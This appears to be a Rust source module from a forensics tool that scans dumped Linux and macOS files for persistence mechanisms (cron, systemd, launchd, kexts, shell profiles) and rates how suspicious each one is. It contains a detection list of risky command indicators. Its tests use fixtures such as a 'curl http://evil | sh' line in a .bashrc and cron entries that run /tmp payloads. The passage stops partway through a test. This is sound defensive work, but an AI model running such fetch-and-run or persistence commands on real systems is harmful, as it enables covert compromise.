//! Persistence analyzers for Linux/macOS.
//!
//! Volatility has no single "persistence" plugin, so we reuse the file-extraction
//! pipeline: the analyst dumps files (or imports them) into a directory, and
//! this module walks that directory looking for the well-known persistence
//! locations and parses the recovered artifacts into structured findings.

use crate::db::ProcRow;
use crate::hash;
use serde::Serialize;
use std::collections::{HashMap, HashSet};
use std::fs;
use std::path::{Path, PathBuf};

/// Files larger than this are skipped to avoid memory blowups on dumps.
const MAX_FILE_BYTES: u64 = 2 * 1024 * 1024;

#[derive(Serialize, Clone, Debug)]
#[serde(rename_all = "camelCase")]
pub struct PersistenceFinding {
    pub os: String,
    pub kind: String,
    pub path: String,
    pub detail: String,
    pub mitre: Option<String>,
    /// confirmed = parsed executable/schedule, suspicious = path-only or risky
    /// indicators, benign = baseline vendor artifact with parsed detail.
    pub confidence: String,
    /// SHA-256 of the source artifact file, when it is a regular file.
    pub sha256: Option<String>,
    /// Process linked by matching the artifact's command path to a case process.
    pub source_pid: Option<i64>,
    pub source_process: Option<String>,
}

/// Walk `root` and return every persistence artifact we recognise.
pub fn analyze_dir(root: &Path) -> Vec<PersistenceFinding> {
    analyze_dir_with_procs(root, &[])
}

/// Same walk, with case processes used to link a finding to the process that
/// references its command path.
pub fn analyze_dir_with_procs(root: &Path, procs: &[ProcRow]) -> Vec<PersistenceFinding> {
    let mut out = Vec::new();
    let mut visited: HashSet<PathBuf> = HashSet::new();
    walk(root, root, &mut out, &mut visited);
    enrich(root, &mut out, procs);
    assign_confidence(&mut out);
    out
}

fn walk(
    base: &Path,
    dir: &Path,
    out: &mut Vec<PersistenceFinding>,
    visited: &mut HashSet<PathBuf>,
) {
    // Canonicalise to defeat symlink/bind-mount cycles.
    let canon = fs::canonicalize(dir).unwrap_or_else(|_| dir.to_path_buf());
    if !visited.insert(canon) {
        return;
    }
    let Ok(entries) = fs::read_dir(dir) else {
        return;
    };
    for entry in entries.flatten() {
        // Never follow symlinks: they can escape the dump root or form cycles.
        let ft = match entry.file_type() {
            Ok(t) => t,
            Err(_) => continue,
        };
        if ft.is_symlink() {
            continue;
        }
        let path = entry.path();
        if ft.is_dir() {
            if is_kext(&path) {
                let info = [
                    path.join("Contents").join("Info.plist"),
                    path.join("Info.plist"),
                ]
                .into_iter()
                .find(|p| p.is_file());
                let detail = info
                    .and_then(|p| plist_detail(&p))
                    .unwrap_or_else(|| "kernel extension bundle".into());
                out.push(PersistenceFinding {
                    os: "macos".into(),
                    kind: "kext".into(),
                    path: rel(base, &path),
                    detail,
                    mitre: Some("T1547.006".into()),
                    confidence: String::new(),
                    sha256: None,
                    source_pid: None,
                    source_process: None,
                });
                continue;
            }
            walk(base, &path, out, visited);
            continue;
        }
        if !ft.is_file() {
            continue;
        }
        // size guard
        if let Ok(m) = fs::metadata(&path) {
            if m.len() > MAX_FILE_BYTES {
                continue;
            }
        }
        let relp = rel(base, &path);
        let lower = relp.to_lowercase();
        let content = read_content(&path);

        // Linux cron
        if is_cron_path(&relp) {
            let mut hits = 0;
            for line in content.lines() {
                let t = line.trim();
                if !looks_like_cron(t) {
                    continue;
                }
                hits += 1;
                out.push(PersistenceFinding {
                    os: "linux".into(),
                    kind: "cron".into(),
                    path: relp.clone(),
                    detail: t.to_string(),
                    mitre: Some("T1053.003".into()),
                    confidence: String::new(),
                    sha256: None,
                    source_pid: None,
                    source_process: None,
                });
            }
            // Files in cron.daily/hourly/... are shell scripts run by cron, not
            // crontabs; record the script itself instead of every line.
            if hits == 0 && is_cron_script_dir(&relp) {
                let detail = content
                    .lines()
                    .map(str::trim)
                    .filter(|l| !l.is_empty() && !l.starts_with('#') && !l.starts_with("#!"))
                    .take(2)
                    .collect::<Vec<_>>()
                    .join(" | ");
                if !detail.is_empty() {
                    out.push(PersistenceFinding {
                        os: "linux".into(),
                        kind: "cron-script".into(),
                        path: relp.clone(),
                        detail,
                        mitre: Some("T1053.003".into()),
                        confidence: String::new(),
                        sha256: None,
                        source_pid: None,
                        source_process: None,
                    });
                }
            }
            continue;
        }

        // Linux init.d runlevel scripts
        if lower.contains("init.d") && !lower.ends_with(".service") {
            let detail = content
                .lines()
                .map(str::trim)
                .filter(|l| !l.is_empty() && !l.starts_with('#'))
                .take(3)
                .collect::<Vec<_>>()
                .join(" | ");
            if !detail.is_empty() {
                out.push(PersistenceFinding {
                    os: "linux".into(),
                    kind: "initd".into(),
                    path: relp.clone(),
                    detail,
                    mitre: Some("T1037.004".into()),
                    confidence: String::new(),
                    sha256: None,
                    source_pid: None,
                    source_process: None,
                });
            }
            continue;
        }

        // Linux rc.local
        if lower.ends_with("rc.local") {
            for line in content.lines() {
                let t = line.trim();
                if t.is_empty() || t.starts_with('#') {
                    continue;
                }
                out.push(PersistenceFinding {
                    os: "linux".into(),
                    kind: "rc".into(),
                    path: relp.clone(),
                    detail: t.to_string(),
                    mitre: Some("T1037.004".into()),
                    confidence: String::new(),
                    sha256: None,
                    source_pid: None,
                    source_process: None,
                });
            }
            continue;
        }

        // Linux systemd timer
        if lower.ends_with(".timer") && content.contains("[Unit]") && content.contains("[Timer]") {
            let mut detail = String::new();
            for line in content.lines() {
                let t = line.trim();
                if t.starts_with("OnCalendar=")
                    || t.starts_with("OnBootSec=")
                    || t.starts_with("OnUnitActiveSec=")
                    || t.starts_with("Unit=")
                {
                    if !detail.is_empty() {
                        detail.push(' ');
                    }
                    detail.push_str(t);
                }
            }
            if detail.is_empty() {
                detail = content
                    .lines()
                    .map(str::trim)
                    .filter(|l| !l.is_empty())
                    .take(3)
                    .collect::<Vec<_>>()
                    .join(" | ");
            }
            out.push(PersistenceFinding {
                os: "linux".into(),
                kind: "systemd-timer".into(),
                path: relp.clone(),
                detail,
                mitre: Some("T1053.006".into()),
                confidence: String::new(),
                sha256: None,
                source_pid: None,
                source_process: None,
            });
            continue;
        }

        // Linux systemd unit. .service files are the real units; .socket and
        // .path are activation units (still worth flagging, but separately) and
        // .target/.mount are noise.
        let is_service = lower.ends_with(".service");
        let is_activation =
            lower.contains("systemd") && (lower.ends_with(".socket") || lower.ends_with(".path"));
        let unit_body = content.contains("[Unit]")
            && (content.contains("[Service]") || content.contains("[Install]"));
        let extensionless = path.extension().is_none();
        if is_service || is_activation || (lower.contains("systemd") && unit_body && extensionless)
        {
            let (kind, keys): (&str, &[&str]) = if is_activation {
                (
                    "systemd-activation",
                    &[
                        "ListenStream=",
                        "ListenDatagram=",
                        "PathExists=",
                        "PathChanged=",
                        "Unit=",
                        "WantedBy=",
                    ],
                )
            } else {
                ("systemd", &["ExecStart=", "ExecStartPre=", "WantedBy="])
            };
            out.push(PersistenceFinding {
                os: "linux".into(),
                kind: kind.into(),
                path: relp.clone(),
                detail: collect_keys(&content, keys),
                mitre: Some("T1543.002".into()),
                confidence: String::new(),
                sha256: None,
                source_pid: None,
                source_process: None,
            });
            continue;
        }

        // macOS Background Task Management (login items / background agents)
        let is_btm = lower.ends_with(".btm")
            || lower.contains("backgrounditems")
            || path_components(&relp)
                .iter()
                .any(|c| c.contains("backgroundtaskmanagement"));
        if is_btm {
            out.push(PersistenceFinding {
                os: "macos".into(),
                kind: "btm".into(),
                path: relp.clone(),
                detail: btm_detail(&path),
                mitre: Some("T1547.015".into()),
                confidence: String::new(),
                sha256: None,
                source_pid: None,
                source_process: None,
            });
            continue;
        }

        // macOS launchd plist (LaunchAgents / LaunchDaemons under /Library or ~/Library)
        if lower.ends_with(".plist")
            && (lower.contains("launchagent")
                || lower.contains("launchdaemon")
                || content.contains("LaunchAgents")
                || content.contains("LaunchDaemons"))
        {
            out.push(PersistenceFinding {
                os: "macos".into(),
                kind: "launchd".into(),
                path: relp.clone(),
                detail: launchd_detail(&path, &content),
                mitre: Some("T1543.001".into()),
                confidence: String::new(),
                sha256: None,
                source_pid: None,
                source_process: None,
            });
            continue;
        }

        // macOS login items
        if lower.contains("loginitem") || lower.contains("login_item") {
            let detail = content
                .lines()
                .map(str::trim)
                .filter(|l| !l.is_empty())
                .take(3)
                .collect::<Vec<_>>()
                .join(" | ");
            out.push(PersistenceFinding {
                os: "macos".into(),
                kind: "loginitem".into(),
                path: relp.clone(),
                detail,
                mitre: Some("T1547.015".into()),
                confidence: String::new(),
                sha256: None,
                source_pid: None,
                source_process: None,
            });
            continue;
        }

        // macOS periodic / emond persistence
        let mac_components = path_components(&relp);
        if mac_components
            .iter()
            .any(|c| c == "periodic" || c.contains("emond"))
        {
            let detail = content
                .lines()
                .map(str::trim)
                .filter(|l| !l.is_empty() && !l.starts_with('#'))
                .take(3)
                .collect::<Vec<_>>()
                .join(" | ");
            if !detail.is_empty() {
                out.push(PersistenceFinding {
                    os: "macos".into(),
                    kind: "periodic".into(),
                    path: relp.clone(),
                    detail,
                    mitre: Some("T1053.003".into()),
                    confidence: String::new(),
                    sha256: None,
                    source_pid: None,
                    source_process: None,
                });
            }
            continue;
        }

        // shell profile persistence
        if lower.ends_with(".bashrc") || lower.ends_with(".profile") || lower.ends_with(".zshrc") {
            for line in content.lines() {
                let t = line.trim();
                if t.starts_with("curl ")
                    || t.starts_with("wget ")
                    || t.contains("nohup ")
                    || t.contains("base64 -d")
                {
                    out.push(PersistenceFinding {
                        os: "linux".into(),
                        kind: "shellprofile".into(),
                        path: relp.clone(),
                        detail: t.to_string(),
                        mitre: Some("T1546.004".into()),
                        confidence: String::new(),
                        sha256: None,
                        source_pid: None,
                        source_process: None,
                    });
                }
            }
        }
    }
}

fn path_components(relp: &str) -> Vec<String> {
    relp.replace('\\', "/")
        .split('/')
        .map(|s| s.to_lowercase())
        .collect()
}

fn is_cron_path(relp: &str) -> bool {
    let comps = path_components(relp);
    comps.iter().any(|c| c == "crontab")
        || comps.iter().any(|c| {
            matches!(
                c.as_str(),
                "crontabs"
                    | "cron.d"
                    | "cron.daily"
                    | "cron.hourly"
                    | "cron.weekly"
                    | "cron.monthly"
            )
        })
}

fn is_cron_script_dir(relp: &str) -> bool {
    path_components(relp).iter().any(|c| {
        matches!(
            c.as_str(),
            "cron.daily" | "cron.hourly" | "cron.weekly" | "cron.monthly"
        )
    })
}

/// A cron entry has five schedule fields (or an @keyword) and is not an
/// environment assignment or a shell statement from a cron.daily script.
fn looks_like_cron(line: &str) -> bool {
    let t = line.trim();
    if t.is_empty() || t.starts_with('#') {
        return false;
    }
    if t.starts_with('@') {
        let word = t.split_whitespace().next().unwrap_or("");
        return matches!(
            word.to_lowercase().as_str(),
            "@reboot"
                | "@yearly"
                | "@annually"
                | "@monthly"
                | "@weekly"
                | "@daily"
                | "@midnight"
                | "@hourly"
        );
    }
    let fields: Vec<&str> = t.split_whitespace().take(5).collect();
    if fields.len() < 5 {
        return false;
    }
    fields.iter().all(|f| {
        if f.is_empty() {
            return false;
        }
        // Reject flags/paths from shell scripts (e.g. `-d`, `/usr/bin/x`).
        if matches!(f.chars().next(), Some('-' | '/' | '.' | '=' | '+')) {
            return false;
        }
        // Month/day names are at most three letters (JAN, MON-FRI), so a
        // long alphabetic run means this is a shell word like `install`.
        let mut alpha_run = 0;
        for c in f.chars() {
            if c.is_ascii_alphabetic() {
                alpha_run += 1;
                if alpha_run > 3 {
                    return false;
                }
            } else {
                alpha_run = 0;
            }
        }
        f.chars().all(|c| {
            c.is_ascii_digit()
                || c.is_ascii_alphabetic()
                || matches!(c, '*' | '/' | ',' | '-' | '?' | '#')
        })
    })
}

fn enrich(base: &Path, findings: &mut [PersistenceFinding], procs: &[ProcRow]) {
    let mut cache: HashMap<String, Option<String>> = HashMap::new();
    for f in findings {
        if f.sha256.is_none() {
            let entry = cache
                .entry(f.path.clone())
                .or_insert_with(|| hash::sha256_file(&base.join(&f.path), |_, _| {}).ok());
            f.sha256 = entry.clone();
        }
        link_process(f, procs);
    }
}

fn link_process(f: &mut PersistenceFinding, procs: &[ProcRow]) {
    let mut best: Option<(&ProcRow, usize)> = None;
    for p in procs {
        let cmd = p.cmd.as_deref().unwrap_or("");
        let proc_path = p.path.as_deref().unwrap_or("");
        for token in f.detail.split_whitespace() {
            let t = token.trim_matches(|c: char| {
                !(c.is_ascii_alphanumeric() || c == '/' || c == '.' || c == '-' || c == '_')
            });
            if t.len() < 4 || !t.starts_with('/') {
                continue;
            }
            if (cmd.contains(t) || proc_path.contains(t))
                && best.map(|(_, len)| t.len() > len).unwrap_or(true)
            {
                best = Some((p, t.len()));
            }
        }
    }
    if let Some((p, _)) = best {
        f.source_pid = Some(p.pid);
        f.source_process = Some(p.name.clone());
    }
}

fn assign_confidence(findings: &mut [PersistenceFinding]) {
    for f in findings {
        f.confidence = confidence_for(f).to_string();
    }
}

/// confirmed = we parsed the command/schedule, suspicious = path-only match or
/// risky indicators, benign = baseline vendor artifact with parsed detail.
fn confidence_for(f: &PersistenceFinding) -> &'static str {
    let detail = f.detail.to_lowercase();
    let path = f.path.replace('\\', "/").to_lowercase();
    let risky = [
        "/tmp/",
        "/var/tmp",
        "/dev/shm",
        "curl ",
        "wget ",
        "base64",
        "nohup",
        "bash -c",
        "sh -c",
        "python -c",
        "chmod +x",
    ];
    if risky.iter().any(|r| detail.contains(r) || path.contains(r)) {
        return "suspicious";
    }
    let parsed = !f.detail.trim().is_empty()
        && f.detail != "kernel extension bundle"
        && !f.detail.starts_with("background task management store");
    if !parsed {
        return "suspicious";
    }
    let baseline = [
        "usr/lib/systemd",
        "lib/systemd",
        "etc/init.d",
        "etc/cron.daily",
        "etc/cron.hourly",
        "etc/cron.weekly",
        "etc/cron.monthly",
        "system/library",
        "library/apple",
        "usr/libexec",
    ];
    if baseline.iter().any(|b| path.contains(b)) {
        "benign"
    } else {
        "confirmed"
    }
}

fn plist_key_relevant(key: &str) -> bool {
    matches!(
        key.to_lowercase().as_str(),
        "label"
            | "program"
            | "programarguments"
            | "runatload"
            | "keepalive"
            | "startinterval"
            | "startcalendarinterval"
            | "bundleidentifier"
            | "name"
            | "url"
            | "executable"
            | "path"
            | "identifier"
            | "developername"
            | "cfbundleidentifier"
            | "cfbundlename"
            | "cfbundleexecutable"
            | "osbundlelibraries"
    )
}

fn truncate_chars(s: &str, max: usize) -> String {
    s.chars().take(max).collect()
}

fn collect_plist(value: &plist::Value, key: Option<&str>, out: &mut Vec<String>) {
    if out.len() >= 8 {
        return;
    }
    match value {
        plist::Value::Dictionary(dict) => {
            for (k, v) in dict {
                collect_plist(v, Some(k), out);
            }
        }
        plist::Value::Array(arr) => {
            for v in arr {
                collect_plist(v, key, out);
            }
        }
        plist::Value::String(s) => {
            if let Some(k) = key {
                if plist_key_relevant(k) {
                    let clean = s.replace(['\n', '\r', '\t'], " ");
                    out.push(format!("{}={}", k, truncate_chars(clean.trim(), 140)));
                }
            }
        }
        plist::Value::Boolean(b) => {
            if let Some(k) = key {
                if plist_key_relevant(k) {
                    out.push(format!("{}={}", k, b));
                }
            }
        }
        plist::Value::Integer(i) => {
            if let Some(k) = key {
                if plist_key_relevant(k) {
                    if let Some(n) = i.as_signed() {
                        out.push(format!("{}={}", k, n));
                    }
                }
            }
        }
        _ => {}
    }
}

fn plist_detail(path: &Path) -> Option<String> {
    let value = plist::Value::from_file(path).ok()?;
    let mut bits = Vec::new();
    collect_plist(&value, None, &mut bits);
    if bits.is_empty() {
        None
    } else {
        Some(truncate_chars(&bits.join(" "), 400))
    }
}

fn launchd_detail(path: &Path, content: &str) -> String {
    if let Some(d) = plist_detail(path) {
        return d;
    }
    let strings: Vec<&str> = content
        .lines()
        .map(str::trim)
        .filter(|l| l.starts_with("<string>") && l.ends_with("</string>"))
        .map(|l| {
            l.trim_start_matches("<string>")
                .trim_end_matches("</string>")
                .trim()
        })
        .filter(|s| !s.is_empty())
        .collect();
    if strings.is_empty() {
        content
            .lines()
            .map(str::trim)
            .filter(|l| !l.is_empty())
            .take(2)
            .collect::<Vec<_>>()
            .join(" ")
    } else {
        format!("strings={}", strings.join(", "))
    }
}

fn btm_detail(path: &Path) -> String {
    plist_detail(path).unwrap_or_else(|| "background task management store (unparsed)".into())
}

fn collect_keys(content: &str, keys: &[&str]) -> String {
    let mut detail = String::new();
    for line in content.lines() {
        let t = line.trim();
        if keys.iter().any(|k| t.starts_with(k)) {
            if !detail.is_empty() {
                detail.push(' ');
            }
            detail.push_str(t);
        }
    }
    if detail.is_empty() {
        detail = content
            .lines()
            .map(str::trim)
            .filter(|l| !l.is_empty())
            .take(3)
            .collect::<Vec<_>>()
            .join(" | ");
    }
    detail
}

fn read_content(path: &Path) -> String {
    let size = fs::metadata(path).map(|m| m.len()).unwrap_or(0);
    if size > MAX_FILE_BYTES {
        return String::new();
    }
    let bytes = fs::read(path).unwrap_or_default();
    let cap = bytes.len().min(MAX_FILE_BYTES as usize);
    String::from_utf8_lossy(&bytes[..cap]).to_string()
}

fn is_kext(path: &Path) -> bool {
    path.file_name()
        .and_then(|n| n.to_str())
        .map(|n| n.ends_with(".kext"))
        .unwrap_or(false)
}

fn rel(base: &Path, path: &Path) -> String {
    path.strip_prefix(base)
        .unwrap_or(path)
        .to_string_lossy()
        .to_string()
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;

    use std::sync::atomic::{AtomicUsize, Ordering};
    static CTR: AtomicUsize = AtomicUsize::new(0);
    fn td() -> PathBuf {
        let n = CTR.fetch_add(1, Ordering::SeqCst);
        let p = std::env::temp_dir().join(format!("persist-test-{}-{}", std::process::id(), n));
        let _ = fs::remove_dir_all(&p);
        fs::create_dir_all(&p).unwrap();
        p
    }

    #[test]
    fn empty_dir_yields_nothing() {
        let td = td();
        assert!(analyze_dir(&td).is_empty());
    }

    #[test]
    fn missing_root_command_errors() {
        // analyze_dir itself just returns empty for non-dir; command handles error.
        let p = std::env::temp_dir().join("does-not-exist-persist");
        let _ = fs::remove_dir_all(&p);
        assert!(analyze_dir(&p).is_empty());
    }

    #[test]
    fn cron_detected() {
        let td = td();
        let p = td.join("cron.d").join("evil");
        fs::create_dir_all(p.parent().unwrap()).unwrap();
        fs::write(&p, "# header\n*/5 * * * * root /tmp/x.sh\n").unwrap();
        let f = analyze_dir(&td);
        assert!(f
            .iter()
            .any(|x| x.kind == "cron" && x.detail.contains("/tmp/x.sh")));
        assert!(!f.iter().any(|x| x.detail == "# header"));
    }

    #[test]
    fn binary_cron_file_does_not_panic() {
        let td = td();
        let p = td.join("cron.d").join("bin");
        fs::create_dir_all(p.parent().unwrap()).unwrap();
        fs::write(&p, [0u8, 1, 2, 3]).unwrap();
        let _ = analyze_dir(&td); // must not panic
    }

    #[test]
    fn systemd_detected() {
        let td = td();
        let p = td.join("evil.service");
        fs::write(&p, "[Unit]\nDescription=x\n[Service]\nExecStart=/opt/bad\n").unwrap();
        let f = analyze_dir(&td);
        assert!(f
            .iter()
            .any(|x| x.kind == "systemd" && x.detail.contains("/opt/bad")));
    }

    #[test]
    fn systemd_without_execstart_falls_back() {
        let td = td();
        let p = td.join("plain.service");
        fs::write(&p, "[Unit]\nDescription=x\n[Service]\nRestart=always\n").unwrap();
        let f = analyze_dir(&td);
        let s = f.iter().find(|x| x.kind == "systemd").unwrap();
        assert!(!s.detail.is_empty());
    }

    #[test]
    fn systemd_requires_unit_and_service() {
        let td = td();
        let p = td.join("note.txt");
        fs::write(&p, "this mentions [Unit] only").unwrap();
        let f = analyze_dir(&td);
        assert!(!f.iter().any(|x| x.kind == "systemd"));
    }

    #[test]
    fn launchd_detected_by_path() {
        let td = td();
        let dir = td.join("LaunchAgents");
        fs::create_dir_all(&dir).unwrap();
        let p = dir.join("com.evil.plist");
        fs::write(
            &p,
            "<plist><dict><key>Label</key><string>com.evil</string></dict></plist>",
        )
        .unwrap();
        let f = analyze_dir(&td);
        assert!(f.iter().any(|x| x.kind == "launchd"));
    }

    #[test]
    fn launchd_extracts_strings() {
        let td = td();
        let dir = td.join("LaunchDaemons");
        fs::create_dir_all(&dir).unwrap();
        let p = dir.join("com.evil.plist");
        fs::write(
            &p,
            "<plist><dict><key>ProgramArguments</key><array><string>/tmp/e</string><string>--flag</string></array></dict></plist>",
        )
        .unwrap();
        let f = analyze_dir(&td);
        let l = f.iter().find(|x| x.kind == "launchd").unwrap();
        assert!(l.detail.contains("/tmp/e"));
    }

    #[test]
    fn plist_outside_launch_dirs_ignored() {
        let td = td();
        let p = td.join("random.plist");
        fs::write(
            &p,
            "<plist><dict><key>Label</key><string>x</string></dict></plist>",
        )
        .unwrap();
        let f = analyze_dir(&td);
        assert!(!f.iter().any(|x| x.kind == "launchd"));
    }

    #[test]
    fn kext_detected_and_not_descended() {
        let td = td();
        let p = td.join("foo.kext");
        fs::create_dir_all(&p).unwrap();
        fs::write(p.join("Info.plist"), "<plist/>").unwrap();
        let f = analyze_dir(&td);
        assert!(f.iter().any(|x| x.kind == "kext"));
        // Info.plist inside bundle should not be treated as launchd.
        assert!(!f.iter().any(|x| x.kind == "launchd"));
    }

    #[test]
    fn rc_local_detected() {
        let td = td();
        let p = td.join("rc.local");
        fs::write(&p, "#!/bin/sh\n/tmp/payload.sh\n").unwrap();
        let f = analyze_dir(&td);
        assert!(f
            .iter()
            .any(|x| x.kind == "rc" && x.detail.contains("/tmp/payload.sh")));
        assert!(!f.iter().any(|x| x.detail.starts_with("#!")));
    }

    #[test]
    fn shell_profile_detected() {
        let td = td();
        let p = td.join(".bashrc");
        fs::write(&p, "alias ls='ls --color'\ncurl http://evil | sh\n").unwrap();
        let f = analyze_dir(&td);
        assert!(f
            .iter()
            .any(|x| x.kind == "shellprofile" && x.detail.contains("curl")));
    }

    #[test]
    fn login_item_detected() {
        let td = td();
        let p = td.join("com.evil.loginitem");
        fs::write(&p, "exec /tmp/e\n").unwrap();
        let f = analyze_dir(&td);
        assert!(f.iter().any(|x| x.kind == "loginitem"));
    }

    #[test]
    fn symlink_cycle_does_not_hang() {
        let td = td();
        let sub = td.join("sub");
        fs::create_dir_all(&sub).unwrap();
        // create a symlink cycle inside sub -> td (only if supported)
        let link = sub.join("loop");
        #[cfg(unix)]
        let _ = std::os::unix::fs::symlink(&td, &link);
        #[cfg(windows)]
        let _ = std::os::windows::fs::symlink_dir(&td, &link);
        fs::write(td.join("x.service"), "[Unit]\n[Service]\nExecStart=/x\n").unwrap();
        let f = analyze_dir(&td);
        // Should still find the service exactly once (no infinite loop).
        assert_eq!(f.iter().filter(|x| x.kind == "systemd").count(), 1);
    }

    #[test]
    fn huge_file_is_skipped() {
        let td = td();
        let p = td.join("big.service");
        // 3 MB of padding that looks like a service
        let mut buf = String::from("[Unit]\n[Service]\nExecStart=/bad\n");
        buf.push_str(&"a".repeat(3 * 1024 * 1024));
        fs::write(&p, buf).unwrap();
        let f = analyze_dir(&td);
        assert!(!f
            .iter()
            .any(|x| x.kind == "systemd" && x.detail.contains("/bad")));
    }

    #[test]
    fn timer_detected() {
        let td = td();
        let p = td.join("evil.timer");
        fs::write(
            &p,
            "[Unit]\nDescription=x\n[Timer]\nOnCalendar=*-*-* 00:00:00\nUnit=evil.service\n",
        )
        .unwrap();
        let f = analyze_dir(&td);
        assert!(f
            .iter()
            .any(|x| x.kind == "systemd-timer" && x.detail.contains("OnCalendar")));
    }

    #[test]
    fn initd_detected() {
        let td = td();
        let dir = td.join("init.d");
        fs::create_dir_all(&dir).unwrap();
        fs::write(dir.join("evil"), "#!/bin/sh\n/tmp/payload.sh\n").unwrap();
        let f = analyze_dir(&td);
        assert!(f
            .iter()
            .any(|x| x.kind == "initd" && x.detail.contains("/tmp/payload.sh")));
    }

    #[test]
    fn cron_daily_shell_lines_are_not_cron_entries() {
        let td = td();
        let dir = td.join("etc/cron.daily");
        fs::create_dir_all(&dir).unwrap();
        fs::write(
            dir.join("logrotate"),
            "#!/bin/sh\nset -e\ninstall -d -o root -g root /var/cache\nif [ -d /run/systemd/system ]; then\n  exit 0\nfi\n",
        )
        .unwrap();
        let f = analyze_dir(&td);
        assert!(!f.iter().any(|x| x.kind == "cron"));
        let s = f.iter().find(|x| x.kind == "cron-script").unwrap();
        assert!(s.detail.contains("install -d"));
    }

    #[test]
    fn cron_env_assignments_are_skipped() {
        let td = td();
        let dir = td.join("etc/cron.d");
        fs::create_dir_all(&dir).unwrap();
        fs::write(
            dir.join("env"),
            "PATH=/usr/bin:/bin\nMAILTO=root\n* * * * * root /x\n",
        )
        .unwrap();
        let f = analyze_dir(&td);
        let cron: Vec<_> = f.iter().filter(|x| x.kind == "cron").collect();
        assert_eq!(cron.len(), 1);
        assert!(cron[0].detail.contains("/x"));
    }

    #[test]
    fn unrelated_name_containing_cron_is_ignored() {
        let td = td();
        fs::write(td.join("syncronize.txt"), "* * * * * root /x\n").unwrap();
        let f = analyze_dir(&td);
        assert!(!f.iter().any(|x| x.kind == "cron"));
    }

    #[test]
    fn systemd_target_and_mount_are_not_units() {
        let td = td();
        let dir = td.join("usr/lib/systemd/system");
        fs::create_dir_all(&dir).unwrap();
        fs::write(
            dir.join("multi-user.target"),
            "[Unit]\nDescription=x\n[Install]\nWantedBy=y\n",
        )
        .unwrap();
        fs::write(dir.join("data.mount"), "[Unit]\n[Mount]\nWhat=/dev/x\n").unwrap();
        let f = analyze_dir(&td);
        assert!(!f.iter().any(|x| x.kind == "systemd"));
    }

    #[test]
    fn systemd_socket_is_activation() {
        let td = td();
        let dir = td.join("usr/lib/systemd/system");
        fs::create_dir_all(&dir).unwrap();
        fs::write(
            dir.join("evil.socket"),
            "[Unit]\n[Socket]\nListenStream=4444\n[Install]\nWantedBy=sockets.target\n",
        )
        .unwrap();
        let f = analyze_dir(&td);
        let s = f.iter().find(|x| x.kind == "systemd-activation").unwrap();
        assert!(s.detail.contains("ListenStream=4444"));
    }

    fn dict(pairs: &[(&str, plist::Value)]) -> plist::Value {
        let mut d = plist::Dictionary::new();
        for (k, v) in pairs {
            d.insert((*k).to_string(), v.clone());
        }
        plist::Value::Dictionary(d)
    }

    #[test]
    fn macos_btm_binary_plist_is_parsed() {
        let td = td();
        let dir =
            td.join("home/u/Library/Application Support/com.apple.backgroundtaskmanagementagent");
        fs::create_dir_all(&dir).unwrap();
        let p = dir.join("backgrounditems.btm");
        dict(&[
            ("Name", plist::Value::String("Evil Agent".into())),
            ("Program", plist::Value::String("/tmp/evil".into())),
            (
                "BundleIdentifier",
                plist::Value::String("com.evil.agent".into()),
            ),
        ])
        .to_file_binary(&p)
        .unwrap();
        let f = analyze_dir(&td);
        let b = f.iter().find(|x| x.kind == "btm").unwrap();
        assert!(b.detail.contains("Evil Agent"));
        assert!(b.detail.contains("/tmp/evil"));
        assert_eq!(b.confidence, "suspicious"); // /tmp in detail
    }

    #[test]
    fn macos_launchd_binary_plist_is_parsed() {
        let td = td();
        let dir = td.join("Library/LaunchDaemons");
        fs::create_dir_all(&dir).unwrap();
        let p = dir.join("com.evil.plist");
        dict(&[
            ("Label", plist::Value::String("com.evil".into())),
            (
                "Program",
                plist::Value::String("/usr/local/bin/evil".into()),
            ),
            (
                "ProgramArguments",
                plist::Value::Array(vec![plist::Value::String("--run".into())]),
            ),
            ("RunAtLoad", plist::Value::Boolean(true)),
        ])
        .to_file_binary(&p)
        .unwrap();
        let f = analyze_dir(&td);
        let l = f.iter().find(|x| x.kind == "launchd").unwrap();
        assert!(l.detail.contains("Label=com.evil"));
        assert!(l.detail.contains("/usr/local/bin/evil"));
        assert_eq!(l.confidence, "confirmed");
    }

    #[test]
    fn kext_info_plist_is_parsed() {
        let td = td();
        let kext = td.join("Evil.kext/Contents");
        fs::create_dir_all(&kext).unwrap();
        dict(&[
            (
                "CFBundleIdentifier",
                plist::Value::String("com.evil.kext".into()),
            ),
            ("CFBundleExecutable", plist::Value::String("Evil".into())),
        ])
        .to_file_binary(kext.join("Info.plist"))
        .unwrap();
        let f = analyze_dir(&td);
        let k = f.iter().find(|x| x.kind == "kext").unwrap();
        assert!(k.detail.contains("com.evil.kext"));
        assert_eq!(k.confidence, "confirmed");
    }

    #[test]
    fn baseline_systemd_is_benign() {
        let td = td();
        let dir = td.join("usr/lib/systemd/system");
        fs::create_dir_all(&dir).unwrap();
        fs::write(
            dir.join("sshd.service"),
            "[Unit]\n[Service]\nExecStart=/usr/sbin/sshd\n",
        )
        .unwrap();
        let f = analyze_dir(&td);
        let s = f.iter().find(|x| x.kind == "systemd").unwrap();
        assert_eq!(s.confidence, "benign");
    }

    #[test]
    fn tmp_payload_is_suspicious() {
        let td = td();
        let dir = td.join("etc/cron.d");
        fs::create_dir_all(&dir).unwrap();
        fs::write(dir.join("evil"), "* * * * * root /tmp/x.sh\n").unwrap();
        let f = analyze_dir(&td);
        let c = f.iter().find(|x| x.kind == "cron").unwrap();
        assert_eq!(c.confidence, "suspicious");
    }

    #[test]
    fn empty_login_item_is_suspicious() {
        let td = td();
        fs::write(td.join("com.evil.loginitem"), "").unwrap();
        let f = analyze_dir(&td);
        let l = f.iter().find(|x| x.kind == "loginitem").unwrap();
        assert_eq!(l.confidence, "suspicious");
    }

    #[test]
    fn findings_carry_file_hash_and_process_link() {
        let td = td();
        let dir = td.join("etc/cron.d");
        fs::create_dir_all(&dir).unwrap();
        fs::write(dir.join("evil"), "* * * * * root /tmp/x.sh\n").unwrap();
        let procs = vec![ProcRow {
            pid: 4242,
            ppid: 1,
            name: "cron".into(),
            path: Some("/usr/sbin/cron".into()),
            cmd: Some("/tmp/x.sh".into()),
            created_utc: None,
            exited_utc: None,
            depth: 0,
            source_plugin: None,
            source_line: None,
        }];
        let f = analyze_dir_with_procs(&td, &procs);
        let c = f.iter().find(|x| x.kind == "cron").unwrap();
        assert_eq!(c.sha256.as_ref().unwrap().len(), 64);
        assert_eq!(c.source_pid, Some(4242));
        assert_eq!(c.source_process.as_deref(), Some("cron"));
    }

    #[test]
    fn macos_dump_smoke() {
        let td = td();
        let daemons = td.join("Library/LaunchDaemons");
        fs::create_dir_all(&daemons).unwrap();
        dict(&[
